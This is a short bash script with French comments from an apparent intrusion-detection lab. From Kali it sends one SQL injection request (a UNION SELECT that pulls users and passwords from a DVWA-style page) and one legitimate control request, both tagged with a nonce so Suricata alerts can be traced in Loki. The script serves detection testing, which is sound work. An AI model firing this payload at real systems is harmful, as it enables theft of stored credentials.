# shellcheck shell=bash disable=SC2154
# Action du scénario S2, exécutée SUR KALI. Émet CODE_MAL / CODE_LEGIT (codes HTTP).
# Injection SQL caractérisée (vue par Suricata sur le port 80 en clair) + requête légitime témoin,
# toutes deux marquées par NONCE pour les retrouver dans Loki. Concaténé derrière lab.conf.
B="http://$PF_WAN_IP"
mal="$B/vulnerabilities/sqli/?id=1%27+UNION+SELECT+user,password+FROM+users--+-&Submit=Submit&nonce=$NONCE"
# curl -w affiche toujours un code (000 si le flux est coupé) : pas de « || echo » qui le doublerait.
printf 'CODE_MAL=%s\n'   "$(curl -s -o /dev/null -w '%{http_code}' -m 8 "$mal" 2>/dev/null)"
sleep 2
printf 'CODE_LEGIT=%s\n' "$(curl -s -o /dev/null -w '%{http_code}' -m 8 "$B/login.php?nonce=$NONCE" 2>/dev/null)"
